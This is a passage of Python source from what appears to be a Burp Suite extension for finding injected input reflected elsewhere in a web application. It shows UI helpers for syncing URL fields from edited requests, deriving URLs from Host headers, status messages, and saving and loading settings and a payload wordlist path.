            self._refl_last_req_seen = seen

    def _poll_editors(self, *args):
        """Runs on the EDT (Swing Timer): mirror manual request edits into the
        URL field. Skips the per-tick byte decoding unless our tab is visible
        and idle, to avoid background CPU/GC churn."""
        try:
            if self._running or self._root is None or not self._root.isShowing():
                return
        except:
            pass
        self._poll_one("inj", self._inj_req_editor, self._inj_url)
        self._poll_one("refl", self._refl_req_editor, self._refl_url)

    def _poll_one(self, slot, req_editor, url_field):
        try:
            req = req_editor.getMessage()
        except:
            return
        if req is None or len(req) == 0:
            return
        try:
            current = u"" + self._helpers.bytesToString(req)
        except:
            return

        last_seen = (self._inj_last_req_seen if slot == "inj"
                     else self._refl_last_req_seen)
        if current == last_seen:
            return
        if slot == "inj":
            self._inj_last_req_seen = current
        else:
            self._refl_last_req_seen = current

        try:
            derived = self._url_from_request(req)
        except:
            derived = None
        if not derived:
            return
        if url_field.getText().strip() == derived:
            return
        url_field.setText(derived)
        if slot == "inj":
            self._inj_last_url = derived
        else:
            self._refl_last_url = derived
        self._set_status("%s URL synced from request (%s)"
                         % ("injection" if slot == "inj" else "reflection",
                            derived))

    def _ensure_url(self, req_bytes, url_str, slot):
        """When the URL field is empty but a request is present, derive the URL
        from the request's Host header + request line and fill the field in."""
        if url_str:
            return url_str
        if req_bytes is None or len(req_bytes) == 0:
            return url_str  # both empty; caller reports the error
        try:
            derived = self._url_from_request(req_bytes)
        except:
            derived = None
        if derived:
            self._set_url_field(slot, derived)
            self._set_status("%s URL auto-filled from request (%s)"
                             % ("injection" if slot == "inj" else "reflection",
                                derived))
            return derived
        return url_str

    def _url_from_request(self, req_bytes):
        info = self._helpers.analyzeRequest(req_bytes)
        headers = info.getHeaders()
        if not headers:
            return None
        path = "/"
        parts = headers[0].split(" ")
        if len(parts) >= 2:
            path = parts[1]
        # Absolute-form request line already carries a full URL.
        low = path.lower()
        if low.startswith("http://") or low.startswith("https://"):
            return path
        host = None
        for h in headers:
            if h.lower().startswith("host:"):
                host = h.split(":", 1)[1].strip()
                break
        if not host:
            return None
        # Scheme is not encoded in the request bytes, so infer it: explicit
        # :80 -> http, :443 -> https, otherwise default to https.
        scheme = "https"
        if ":" in host:
            portstr = host.rsplit(":", 1)[1]
            if portstr == "80":
                scheme = "http"
            elif portstr == "443":
                scheme = "https"
        if not path.startswith("/"):
            path = "/" + path
        return "%s://%s%s" % (scheme, host, path)

    def _set_status(self, text):
        run_later(lambda: self._status_label.setText("Status: " + text))

    def _fail(self, msg):
        """Surface a hard failure both on the status line and as a dialog."""
        self._set_status("error: " + msg)

        def show():
            JOptionPane.showMessageDialog(self._root, msg,
                                          "Inject Reflect Finder",
                                          JOptionPane.ERROR_MESSAGE)
        run_later(show)

    def _append_row(self, run, row):
        def add():
            self._runs.append(run)
            self._table_model.addRow(row)
        run_later(add)

    def _save_settings(self, inj_url, inj_req, refl_url, refl_req):
        try:
            cb = self._callbacks
            cb.saveExtensionSetting("irf.inj_url", inj_url)
            cb.saveExtensionSetting("irf.refl_url", refl_url)
            cb.saveExtensionSetting("irf.inj_req",
                                    self._helpers.bytesToString(inj_req))
            cb.saveExtensionSetting("irf.refl_req",
                                    self._helpers.bytesToString(refl_req))
        except:
            pass

    def _load_settings(self):
        try:
            cb = self._callbacks
            inj_url = cb.loadExtensionSetting("irf.inj_url")
            refl_url = cb.loadExtensionSetting("irf.refl_url")
            inj_req = cb.loadExtensionSetting("irf.inj_req")
            refl_req = cb.loadExtensionSetting("irf.refl_req")
            if inj_url:
                self._inj_url.setText(inj_url)
                self._inj_last_url = inj_url
            if refl_url:
                self._refl_url.setText(refl_url)
                self._refl_last_url = refl_url
            if inj_req:
                inj_bytes = self._helpers.stringToBytes(inj_req)
                self._inj_req_editor.setMessage(inj_bytes, True)
                self._mark_req_seen("inj", inj_bytes)
            if refl_req:
                refl_bytes = self._helpers.stringToBytes(refl_req)
                self._refl_req_editor.setMessage(refl_bytes, True)
                self._mark_req_seen("refl", refl_bytes)

            wl_path = cb.loadExtensionSetting("irf.wordlist_path")
            if wl_path:
                try:
                    payloads = self._read_wordlist(wl_path)
                    if payloads:
                        self._custom_payloads = list(payloads)
                        import os
                        name = os.path.basename(wl_path)
                        self._custom_label = CUSTOM_WORDLIST_PREFIX + name
                        self._payloads = list(payloads)
                        self._set_custom_combo_item(self._custom_label)
                        self._wordlist_label.setText(
                            "(%d payloads)" % len(payloads))
                except:
                    pass
        except:
            pass
